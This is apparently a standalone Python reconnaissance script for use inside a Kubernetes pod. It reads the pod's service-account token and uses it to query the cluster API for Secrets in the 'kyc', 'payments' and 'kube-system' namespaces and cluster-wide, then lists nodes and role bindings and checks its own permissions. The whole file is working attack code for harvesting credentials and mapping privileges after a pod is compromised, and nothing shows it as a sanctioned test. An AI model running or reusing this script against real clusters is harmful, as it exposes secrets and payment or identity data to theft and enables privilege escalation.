import ssl, urllib.request, urllib.error, json
T='/var/run/secrets/kubernetes.io/serviceaccount/token'
CA='/var/run/secrets/kubernetes.io/serviceaccount/ca.crt'
tok=open(T).read().strip()
ctx=ssl.create_default_context(cafile=CA)
def req(path, method='GET', body=None, ns=None):
    url='https://10.43.0.1:443'+path
    h={'Authorization':'Bearer '+tok}
    data=None
    if body is not None:
        data=json.dumps(body).encode(); h['Content-Type']='application/json'
    r=urllib.request.Request(url, data=data, headers=h, method=method)
    try:
        x=urllib.request.urlopen(r, context=ctx, timeout=10)
        return x.status, x.read(4000).decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read(600).decode('utf-8','replace')
    except Exception as e:
        return 'ERR', str(e)
checks=[
 ('/version',),
 ('/api/v1/namespaces/kyc/secrets',),
 ('/api/v1/namespaces/payments/secrets',),
 ('/api/v1/namespaces/kube-system/secrets',),
 ('/api/v1/secrets',),
 ('/api/v1/nodes',),
 ('/apis/rbac.authorization.k8s.io/v1/clusterrolebindings',),
]
for c in checks:
    s,b=req(c[0])
    print('##', c[0], s)
    print(b[:1200])
print('## SSRR kube-system')
s,b=req('/apis/authorization.k8s.io/v1/selfsubjectrulesreviews','POST',{'apiVersion':'authorization.k8s.io/v1','kind':'SelfSubjectRulesReview','spec':{'namespace':'kube-system'}})
print(s); print(b[:3000])
print('## SSRR all')
s,b=req('/apis/authorization.k8s.io/v1/selfsubjectrulesreviews','POST',{'apiVersion':'authorization.k8s.io/v1','kind':'SelfSubjectRulesReview','spec':{'namespace':''}})
print(s); print(b[:3000])
